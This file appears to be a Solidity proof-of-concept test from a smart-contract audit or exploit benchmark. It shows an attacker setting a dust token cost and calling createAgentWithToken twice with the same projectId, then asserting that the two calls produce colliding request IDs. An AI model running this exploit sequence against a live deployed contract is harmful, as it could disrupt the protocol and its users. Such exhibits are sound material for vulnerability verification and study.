// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L10_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xA77AC4E);
    string constant BASE64 = "eyJ0eXBlIjoiREEifQ==";

    function _setupDustCost() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1);
    }

    function _fundAttacker() private {
        mockToken.mint(ATTACKER, 1000);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _trySecondCreate() private returns (bool ok, bytes32 req) {
        vm.prank(ATTACKER);
        try blueprint.createAgentWithToken(
            projectId, BASE64, address(0), "https://b", address(mockToken)
        ) returns (bytes32 r) {
            return (true, r);
        } catch {
            return (false, bytes32(0));
        }
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _victim(ATTACKER);
        _attacker(ATTACKER);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupDustCost();
        _fundAttacker();

        vm.prank(ATTACKER);
        bytes32 req1 = blueprint.createAgentWithToken(
            projectId, BASE64, address(0), "https://a", address(mockToken)
        );

        (bool secondOk, bytes32 req2) = _trySecondCreate();

        assertTrue(secondOk, "second createAgent reverted: projectId already exists");
        assertEq(req1, req2, "requestID collision expected");
    }
}
